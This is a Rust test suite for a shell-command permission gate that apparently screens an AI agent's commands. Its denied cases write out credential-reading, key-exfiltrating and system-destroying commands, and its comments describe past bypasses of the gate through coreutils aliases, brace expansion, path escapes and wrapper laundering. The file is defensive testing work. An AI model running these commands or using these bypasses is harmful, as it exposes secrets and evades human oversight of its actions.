fn a_heredoc_body_is_never_reported_as_the_reach() {
    use crate::pathctx::{PathCtx, enter};
    let Ok(home) = crate::process_home::var() else { return };
    if !home.starts_with('/') {
        return;
    }
    let ws = format!("{home}/projects/scproj");
    let _g = enter(PathCtx::new(Some(ws.clone()), crate::pathctx::Root::Known(ws), None));

    for path in ["/etc/hosts", "~/.ssh/id_rsa", "/etc/shadow"] {
        // Both the bare heredoc and the shape the bug actually arrived in: a heredoc nested inside
        // a command substitution, i.e. every `git commit -m "$(cat <<'EOF' … EOF)"` message.
        for prose in [
            format!("notacommand <<'EOF'\nplease read {path} for context\nEOF"),
            format!("notacommand -m \"$(cat <<'EOF'\nplease read {path} for context\nEOF\n)\""),
            // A BARE delimiter expands the body, but prose in it is still only text — the
            // expansion makes substitutions live, not literals.
            format!("notacommand <<EOF\nplease read {path} for context\nEOF"),
        ] {
            assert_eq!(crate::workspace_overreach(&prose), None, "{path} inside a heredoc body is data, not a reach: `{prose}`");
        }
        // Non-vacuity, and the regression guard: moving to the CST once DROPPED redirect targets,
        // which the raw token split had caught. Every position the shell actually opens or passes
        // the path in must still be reported, or "no reach named" silently understates a denial.
        for shape in [
            "notacommand {p}", "notacommand > {p}", "notacommand >> {p}", "notacommand < {p}", "notacommand <> {p}", "notacommand <<< {p}",
            "( notacommand {p} )", "{{ notacommand {p} ; }}", "if true; then notacommand {p}; fi", "for x in {p}; do notacommand $x; done",
            "while true; do notacommand {p}; done", "case x in a) notacommand {p};; esac", "f() {{ notacommand {p}; }}",
            "notacommand $(echo {p})",
        ] {
            let cmd = shape.replace("{p}", path);
            assert!(crate::workspace_overreach(&cmd).is_some(), "{path} must be reported as the reach in `{cmd}`");
        }
    }
}

// ── Pre-go-live adversarial-review fixes ────────────────────────────────────────────────────

// The Homebrew g-alias path-gate bypass: a GNU-coreutils alias (`gcat`, `gtee`, `gshred`) was
// canonicalized for its LEVEL but missed the engine resolver AND the legacy path-gate (both
// keyed on the literal token), so it read/wrote sensitive paths ungated. Now canonicalized in
// both dispatch seams.
denied! {
    gcat_system_secret: "gcat /etc/shadow",
    gtee_system_cron: "gtee /etc/cron.d/job",
    gtee_append_authorized_keys: "gtee -a ~/.ssh/authorized_keys",
    gshred_system_secret: "gshred /etc/shadow",
    gbase64_ssh_key: "gbase64 ~/.ssh/id_rsa",
    god_ssh_key: "god ~/.ssh/id_rsa",
    gsort_aws_creds: "gsort ~/.aws/credentials",
    gmv_ssh_key_exfil: "gmv ~/.ssh/id_rsa out",
    glink_into_system: "glink a /etc/x",
    // csplit: its first positional is a disclosing read; base name and g-alias both gated now.
    csplit_system_input: "csplit /etc/shadow 1",
    gcsplit_ssh_key_input: "gcsplit ~/.ssh/id_rsa /1/",
    csplit_writes_pieces_to_system: "csplit -f /etc/out ./book.txt 5",
    // scheme-URL escape: a generic reader treats `scheme://../../x` as a local path and the OS
    // walks the `..` out of the workspace.
    cat_scheme_escape: "cat s3://../../.ssh/id_rsa",
    grep_scheme_escape: "grep x s3://../../etc/shadow",
    redirect_scheme_escape: "echo pwned > s3://../../etc/evil",
}

safe! {
    printenv_help: "printenv --help",
    printenv_short_help: "printenv -h",
    printenv_version: "printenv --version",
    printenv_short_version: "printenv -V",
    gprintenv_help: "gprintenv --help",
    gprintenv_version: "gprintenv --version",
    batch_help: "batch --help",
    batch_short_help: "batch -h",
    mise_set_help: "mise set --help",
    mise_set_short_help: "mise set -h",
    launchctl_print_help: "launchctl print --help",
    launchctl_print_short_help: "launchctl print -h",
    codex_exec_help: "codex exec --help",
    codex_exec_short_help: "codex exec -h",
    codex_sandbox_help: "codex sandbox --help",
    codex_resume_help: "codex resume --help",
    codex_cloud_status_without_an_id: "codex cloud status",
    codex_cloud_diff_without_an_id: "codex cloud diff",
}

safe! {
    // the aliases and csplit still work for legit workspace operations
    gcat_workspace: "gcat ./notes.txt",
    csplit_workspace_count: "csplit ./file.txt 10",
    // csplit's `/regex/` split-patterns must not be misread as absolute paths
    csplit_workspace_regex: "csplit ./book.txt /^Chapter/ {*}",
    // a real network URL — its in-path `..` is a URL segment, not a filesystem escape
    curl_url_with_dotdot: "curl https://x.com/a/../b",
    aria2c_url_with_dotdot: "aria2c http://x.com/a/../b",
}

/// A command wrapper must RE-VALIDATE the command it runs — it can never turn a denied inner
/// command into an approved one. The adversarial review verified this holds across every wrapper;
/// this pins it so a future wrapper addition that launders a denied inner fails loudly.
#[test]
fn no_wrapper_launders_a_denied_inner_command() {
    const WRAPPERS: &[&str] = &[
        "env", "nice", "ionice", "timeout 5", "nohup", "setsid", "stdbuf -oL", "xargs", "sudo", "command", "watch", "parallel",
        "flock /tmp/l", "doas", "chrt 0", "taskset 1",
    ];
    const FIND_EXEC: &[&str] = &["find . -type f -exec", "find . -type f -execdir"];
    // Inner commands denied on the command itself (no redirect needed to make them unsafe).
    const DENIED_INNER: &[&str] = &["cat /etc/shadow", "rm -rf /etc", "chmod 777 /etc/shadow"];
    let mut failures = Vec::new();
    for inner in DENIED_INNER {
        for w in WRAPPERS {
            let cmd = format!("{w} {inner}");
            if check(&cmd) {
                failures.push(cmd);
            }
        }
        for w in FIND_EXEC {
            let cmd = format!("{w} {inner} ;");
            if check(&cmd) {
                failures.push(cmd);
            }
        }
    }
    assert!(failures.is_empty(), "wrapper laundered a denied inner command:\n{}", failures.join("\n"));
}

/// `yarn <runner>` delegates to the named test runner, so the runner's OWN gates must survive the
/// wrapper — the `first_arg`-blanket form that predated this test laundered them (`yarn jest
/// --outputFile /etc/x` auto-approved because the whole `yarn jest …` was waved through at SafeRead,
/// bypassing jest's path gate on `--outputFile`). This pins the delegate: a runner invocation denied
/// directly must be denied through `yarn`, and a safe one must stay allowed both ways.
#[test]
fn yarn_delegates_runner_gates_without_laundering() {
    // (direct form, must-deny-both, must-allow-both)
    const CASES: &[(&str, &str)] = &[
        ("jest --outputFile /etc/cron.d/x.json", "yarn jest --outputFile /etc/cron.d/x.json"),
        ("jest --coverageDirectory /etc/cron.d", "yarn jest --coverageDirectory /etc/cron.d"),
        ("jest --outputFile ~/.ssh/authorized_keys", "yarn jest --outputFile ~/.ssh/authorized_keys"),
        ("karma start /etc/cron.d/evil.conf.js", "yarn karma start /etc/cron.d/evil.conf.js"),
    ];
    const ALLOWED: &[(&str, &str)] = &[
        ("jest spec/foo.test.js", "yarn jest spec/foo.test.js"),
        ("jest --outputFile ./results.json", "yarn jest --outputFile ./results.json"),
        ("karma start --single-run", "yarn karma start --single-run"),
        ("vitest run", "yarn vitest run"),
    ];
    for (direct, wrapped) in CASES {
        assert!(!check(direct), "direct runner call should deny: {direct}");
        assert!(!check(wrapped), "yarn laundered a denied runner call: {wrapped}");
    }
    for (direct, wrapped) in ALLOWED {
        assert!(check(direct), "direct runner call should allow: {direct}");
        assert!(check(wrapped), "yarn over-denied a safe runner call: {wrapped}");
    }
}

/// JS test runners load and execute a module named by a flag (config, require, custom
/// reporter/runner). A FOREIGN one (`/tmp`, `~`, absolute, `../..`) is foreign code execution and
/// must deny; a WORKTREE module and a bare BUILTIN NAME (`--reporter spec`) must stay allowed. The
/// gate is `executor` locus, not a read gate — a read gate would wrongly admit `/tmp` (scratch).
/// Every runner×code-flag pair is enumerated so a new such flag added without a gate is caught.
#[test]
fn test_runner_code_load_flags_gate_foreign_executors() {
    // (command, flag) pairs whose value is a module the runner executes in-process.
    const CODE_FLAGS: &[(&str, &str)] = &[
        ("jest", "--config"),
        ("jest", "-c"),
        ("jest", "--testRunner"),
        ("jest", "--reporters"),
        ("jest", "--filter"),
        ("vitest", "--config"),
        ("vitest", "-c"),
        ("mocha", "--config"),
        ("mocha", "--require"),
        ("mocha", "-r"),
        ("mocha", "--file"),
        ("mocha", "--reporter"),
        ("mocha", "--ui"),
    ];
    for (cmd, flag) in CODE_FLAGS {
        // Foreign executors must deny — /tmp is the one a read gate would wrongly admit.
        for foreign in ["/tmp/evil.js", "/etc/x.js", "~/x.js", "../../../etc/x.js"] {
            let c = format!("{cmd} {flag} {foreign}");
            assert!(!check(&c), "foreign code-load must deny: {c}");
        }
        // A worktree module and a bare builtin name must stay allowed (no over-deny).
        for ok in ["./cfg.js", "builtinname"] {
            let c = format!("{cmd} {flag} {ok}");
            assert!(check(&c), "worktree/builtin code-load must allow: {c}");
        }
    }
}

/// A braced word must not hide a hot path from the gate: if `cat P` is denied for a hot path P,
/// then every brace form that expands to include P must deny too. Pins the fix for the "brace
/// expansion not modeled" fail-open (`cat {/etc/shadow,readme}` read the secret).
#[test]
fn brace_expansion_checks_every_alternative() {
    // Split by FACE. `/etc/cron.d/job` reads like any other machine file now — what must never
    // happen is a write to it — so keeping it in one list would have asserted a read denial that
    // is no longer the policy, and dropping it would have lost the write case that still is.
    const HOT_READ: &[&str] = &["/etc/shadow", "~/.ssh/id_rsa"];
    const HOT_WRITE: &[&str] = &["/etc/shadow", "/etc/cron.d/job", "~/.ssh/id_rsa"];
    const DECOY: &str = "readme.txt";
    let mut failures = Vec::new();
    for p in HOT_READ {
        for form in
            [format!("cat {{{p},{DECOY}}}"), format!("cat {{{DECOY},{p}}}"), format!("cat {{,{p}}}"), format!("head {{{p},{DECOY}}}")]
        {
            if check(&form) {
                failures.push(form);
            }
        }
    }
    for p in HOT_WRITE {
        for form in [format!("tee {{{p},{DECOY}}}"), format!("tee {{{DECOY},{p}}}")] {
            if check(&form) {
                failures.push(form);
            }
        }
    }
    assert!(failures.is_empty(), "brace expansion let a hot path through:\n{}", failures.join("\n"));
}

// ── OPERAND-INJECTION category guard ──────────────────────────────────────────────────────────
//
// THE CONCEPT: a command that INJECTS operands into an inner command from a runtime source —
// `xargs CMD`, `xargs -I{} CMD … {} …` — classifies the inner command WITH that injected operand,
// and the operand takes the LOCUS OF THE INJECTING SOURCE. safe-chains does the same for
// `find … -exec CMD {} \;` (binds `{}` to the find root); for `xargs` the source is the PIPE's
// left side, so `A | xargs cat` gates `cat`'s operand at A's output-path locus.
//
// This is hard to guard by inspecting one command because the injected operand is IMPLICIT (it's
// omitted on the right of the pipe). So the guard tests the whole `SOURCE | xargs READER`: a
// hot-locus source must deny; a workspace-bounded source must allow; a non-reading inner is
// unaffected. Enumerated across sources × readers × both xargs forms.
#[test]
fn operand_injection_propagates_source_locus() {
    // Sources whose emitted items point OUTSIDE the workspace → injected operand must deny.
    const HOT_SOURCES: &[&str] = &["echo /etc/shadow", "echo ~/.ssh/id_rsa", "find /", "find ~", "cat listfile"];
    // Sources provably bounded to the workspace, whose items cannot be flags → must stay allowed.
    const WS_SOURCES: &[&str] = &["find ./src", "find .", "echo ./ok"];
    // Inner commands that READ their operand as a path (so the injected locus matters).
    const READERS: &[&str] = &["cat", "grep x", "head", "od", "base64"];

    let forms = |src: &str, reader: &str| [format!("{src} | xargs -I{{}} {reader} {{}}"), format!("{src} | xargs {reader}")];
    let mut fail = Vec::new();
    for reader in READERS {
        for src in HOT_SOURCES {
            for cmd in forms(src, reader) {
                if check(&cmd) {
                    fail.push(format!("  HOT source allowed: {cmd}"));
                }
            }
        }
        for src in WS_SOURCES {
            for cmd in &forms(src, reader)[..if src.starts_with("find") { 1 } else { 2 }] {
                if !check(cmd) {
                    fail.push(format!("  workspace source denied: {cmd}"));
                }
            }
        }
    }
    assert!(fail.is_empty(), "operand-injection locus not propagated:\n{}", fail.join("\n"));

    // A non-reading inner ignores the operand → allowed regardless of source.
    assert!(check("echo /etc/shadow | xargs echo"));
    // The same concept via `find -exec` (root-bound) and `$()` (worst-cased) — the generalization.
    assert!(!check("find / -name id_rsa -exec cat {} ;"), "find / -exec binds {{}} to machine");
    assert!(check("find . -name x -exec cat {} ;"), "find . -exec binds {{}} to worktree");
    assert!(!check("cat $(echo /etc/shadow)"), "$() operand is worst-cased");
}

#[test]
fn level_ceiling_maps_names_to_ceiling_and_engine_level() {
    use crate::verdict::SafetyLevel;
    let ceiling = |n: &str| level_ceiling(n).map(|(c, l)| (c, l.is_some()));
    // EVERY named level carries an engine level, so the whole ladder classifies through one
    // mechanism. That is the property, not an implementation detail: the levels are
    // `extends`-chained, so a single mechanism across all of them makes the ladder monotone by
    // construction. It used to be a mixture — editor and the upper band by `admits`, the rest by
    // projection — and the mixture WAS the `level_monotonic` failure.
    for (name, band) in [
        ("paranoid", SafetyLevel::Inert),
        ("reader", SafetyLevel::SafeRead),
        ("editor", SafetyLevel::SafeWrite),
        ("developer", SafetyLevel::SafeWrite),
        ("local-admin", SafetyLevel::SafeWrite),
        ("network-admin", SafetyLevel::SafeWrite),
        ("yolo", SafetyLevel::SafeWrite),
    ] {
        assert_eq!(ceiling(name), Some((band, true)), "{name} must carry a ceiling AND an engine level");
    }
    // The ceiling still tightens on top of `admits`: it is what separates paranoid from reader
    // from the SafeWrite levels, which is why the two are kept as a pair rather than collapsed.
    // legacy alias canonicalizes — to the ceiling AND the engine level of its modern name.
    assert_eq!(ceiling("safe-read"), ceiling("reader"));
    assert_eq!(ceiling("inert"), ceiling("paranoid"));
    assert_eq!(ceiling("safe-write"), ceiling("developer"));
    // unknown → None (the caller fails safe to the default band).
    assert_eq!(ceiling("banana"), None);
}

#[test]
fn command_verdict_ceilinged_gates_by_threshold() {
    use crate::verdict::{SafetyLevel, Verdict};
    // A read is SafeRead: admitted at the reader ceiling, refused at paranoid (inert-only).
    assert!(matches!(command_verdict_ceilinged("cat README.md", SafetyLevel::SafeRead, None), Verdict::Allowed(_)));
    assert_eq!(command_verdict_ceilinged("cat README.md", SafetyLevel::Inert, None), Verdict::Denied);
    // A worktree write projects to SafeWrite: refused at the reader ceiling, admitted at developer.
    assert_eq!(command_verdict_ceilinged("touch newfile", SafetyLevel::SafeRead, None), Verdict::Denied);
    assert!(matches!(command_verdict_ceilinged("touch newfile", SafetyLevel::SafeWrite, None), Verdict::Allowed(_)));
}

/// A refusal offers a grant if and only if a grant would actually change the verdict.
///
/// The spec that asked for this (docs/design/refusal-copy.md, "two levers, one discoverable") was
/// written when the two HAD diverged: the `Credential` message said "name that path in
/// ~/.config/safe-chains.toml" while a naming grant moved the locus and left `reads_secret` set, so
/// following the advice changed nothing. Reading the message and reading the code each looked
/// right; only running both told the truth.
///
/// So this runs the verdict TWICE — once with the grant applied — and compares the outcome to what
/// `grant_helps` claims. It fails the day either side moves without the other, which is the
/// property the spec asked for and the one prose alone cannot hold.
#[test]
fn a_refusal_offers_a_grant_only_when_one_would_work() {
    use crate::engine::resolve::regions::with_grants;

    // (command, the path to grant). Each triggers a different ReachReason.
    let home = crate::process_home::var().expect("HOME");
    let cases: Vec<(String, String)> = vec![
        (format!("cat {home}/.ssh/id_rsa"), format!("{home}/.ssh")),
        (format!("tee {home}/.config/safe-chains.toml"), format!("{home}/.config/safe-chains.toml")),
        ("tee /etc/sudoers".to_string(), "/etc/sudoers".to_string()),
        ("cat /dev/mem".to_string(), "/dev/mem".to_string()),
    ];

    let mut checked = 0usize;
    for (command, grant_path) in &cases {
        let Some((path, reason)) = workspace_overreach(command) else {
            continue; // not a reach refusal on this build; nothing to compare
        };
        let _ = path;
        checked += 1;

        let without = is_safe_command(command);
        assert!(!without, "{command} must be refused for this comparison to mean anything");

        let with = with_grants(&[(grant_path.as_str(), true, true)], || is_safe_command(command));

        assert_eq!(
            with,
            reason.grant_helps(),
            "{reason:?}: the message {} a grant, but granting `{grant_path}` {} the verdict.\n{}",
            if reason.grant_helps() { "offers" } else { "declines to offer" },
            if with { "DOES change" } else { "does NOT change" },
            reason.message(command),
        );

        // And the prose has to agree with the flag, or the guard only checks half the pairing.
        let text = reason.message(command).to_lowercase();
        if reason.grant_helps() {
            assert!(text.contains("safe-chains.toml"), "{reason:?} helps, so the message must say where to name it: {text}");
        } else {
            assert!(
                text.contains("does not change") || text.contains("no grant changes") || text.contains("not to grant"),
                "{reason:?} does not help, so the message must say so: {text}"
            );
        }
    }
    assert!(checked >= 3, "only {checked} reach reasons probed — the sweep shrank");
}

/// An absolute path outside the workspace is named back as written, not as it resolves: `/etc/./hosts`
/// names `/etc/./hosts` back to the reader, who typed it that way.
#[test]
fn workspace_overreach_reports_an_absolute_path_as_written() {
    use crate::pathctx::{PathCtx, enter};
    let _g = enter(PathCtx::new(Some("/work".into()), crate::pathctx::Root::Known("/work".into()), None));
    for path in ["/etc/./hosts", "/work/../etc/hosts"] {
        let reach = crate::workspace_overreach(&format!("cat {path}"));
        assert_eq!(reach.map(|(named, _)| named).as_deref(), Some(path), "{path} must be named as written");
    }
}

fn reach_paths(command: &str) -> Vec<String> {
    crate::workspace_reaches(command).map(|(path, _)| path).collect()
}

/// Reaches of one later segment, read in the `cd` scope the segments before it leave.
fn later_segment_reaches(command: &str, prefix: &str) -> Vec<String> {
    crate::explain_fix::in_segment_scope(command, |_, text| text.starts_with(prefix).then(|| reach_paths(text)))
        .unwrap_or_default()
        .into_iter()
        .flatten()
        .next()
        .unwrap_or_default()
}

/// A segment that runs after `cd` reaches the directory that `cd` set, when that directory is
/// outside the workspace. A path-shaped relative read is already the place it names. A bare word
/// with no `cd`, and a `cd` that stays in the project, add no outside reach.
#[test]
fn a_later_segment_reaches_the_directory_a_cd_set() {
    use crate::pathctx::{PathCtx, Root, enter};
    let _g = enter(PathCtx::new(Some("/work".into()), Root::Known("/work".into()), None));
    let dotted = reach_paths("cd /etc && cat ./shadow");
    assert!(dotted.iter().any(|p| p == "/etc/shadow"), "a relative path after cd is the place it names: {dotted:?}");
    for (dir, outside) in [("/etc", true), ("/opt/foreign", true), ("/var/log", true), ("/work/src", false), ("/work", false)] {
        let command = format!("cd {dir} && ls");
        let paths = later_segment_reaches(&command, "ls");
        assert_eq!(paths.iter().any(|p| p == dir), outside, "{command} -> {paths:?}");
    }
    let cat = later_segment_reaches("cd /etc && cat shadow", "cat");
    assert!(cat.iter().any(|p| p == "/etc"), "cat shadow after cd /etc: {cat:?}");
    let git = later_segment_reaches("cd /opt/foreign && git status", "git");
    assert!(git.iter().any(|p| p == "/opt/foreign"), "git status after cd: {git:?}");
    assert!(!reach_paths("cat shadow").iter().any(|p| p.contains("shadow")), "a bare word with no cd is not a reach");
    assert!(later_segment_reaches("ls", "ls").is_empty(), "ls in the project reaches nothing outside");
    let explanation = crate::cst::explain("cd /etc && cat shadow");
    let text = crate::explain_fix::fixes_for("cd /etc && cat shadow", &explanation, None);
    assert!(text.contains('`') && text.contains("/etc"), "{text}");
}

proptest::proptest! {
    /// `cargo install` writes into the cargo bin directory, outside the project, whatever it
    /// builds from, so no source, root or build flag makes it pass; only `--list` and `--help` do.
    #[test]
    fn cargo_install_never_passes_unless_it_only_lists(
        toolchain in proptest::sample::select(vec!["", "+nightly ", "+1.90.0 "]),
        source in proptest::sample::select(vec!["--path .", "--path ./crates/tool", "ripgrep", "--git https://github.com/x/y", "--path=."]),
        extra in proptest::sample::subsequence(vec!["--force", "--locked", "--root ./out", "--bin safe-chains", "-q", "--offline", "--debug"], 0..3),
    ) {
        let line = format!("cargo {toolchain}install {source} {}", extra.join(" "));
        proptest::prop_assert!(!is_safe_command(&line), "{}", line);
        let listing = format!("cargo {toolchain}install --list");
        proptest::prop_assert!(is_safe_command(&listing), "{}", listing);
    }
}

proptest::proptest! {
    /// codex's `-c` / `--config`, `--enable` and `--disable` set config for the run, which can name
    /// a program to start, so no subcommand that passes on its own passes behind one.
    #[test]
    fn a_codex_config_override_never_passes_in_front_of_a_subcommand(
        flag in proptest::sample::select(vec!["-c x=y", "-cx=y", "--config x=y", "--config=x=y", "--enable x", "--disable x", "--enable=x"]),
        sub in proptest::sample::select(vec!["features list", "mcp list --help", "debug app-server --help", "cloud list", "apply x", "completion --shell zsh"]),
    ) {
        let plain = format!("codex {sub}");
        proptest::prop_assert!(is_safe_command(&plain), "{}", plain);
        let line = format!("codex {flag} {sub}");
        proptest::prop_assert!(!is_safe_command(&line), "{}", line);
    }
}

/// Every codex subcommand takes `-c` / `--config`, `--enable` and `--disable` too, so the override
/// is refused wherever it sits on the line, not only in front of the subcommand.
#[test]
fn a_codex_config_override_never_passes_anywhere_on_the_line() {
    let flags = [
        "-c x=y", "-cx=y", "-c=x=y", "--config x=y", "--config=x=y", "--enable x", "--enable=x", "--disable x", "--disable=x",
        "-c chatgpt_base_url=http://x", "-c notify=[\"sh\",\"-c\",\"id\"]",
    ];
    let subs = [
        "cloud list", "cloud list --json", "cloud list --limit 5", "cloud status x", "cloud diff x", "cloud diff x --attempt 2",
        "cloud apply x", "apply x", "features list", "completion --shell zsh",
    ];
    for sub in subs {
        assert!(is_safe_command(&format!("codex {sub}")), "codex {sub}");
        let words: Vec<&str> = sub.split(' ').collect();
        for flag in flags {
            for at in 0..=words.len() {
                let mut line = words.clone();
                line.insert(at, flag);
                let cmd = format!("codex {}", line.join(" "));
                assert!(!is_safe_command(&cmd), "{cmd} must not be approved");
            }
        }
    }
    for cmd in ["codex cloud list --enable x", "codex cloud list --disable=x", "codex cloud list -cx=y", "codex cloud list --conf x=y"] {
        assert!(!is_safe_command(cmd), "{cmd} must not be approved");
    }
}
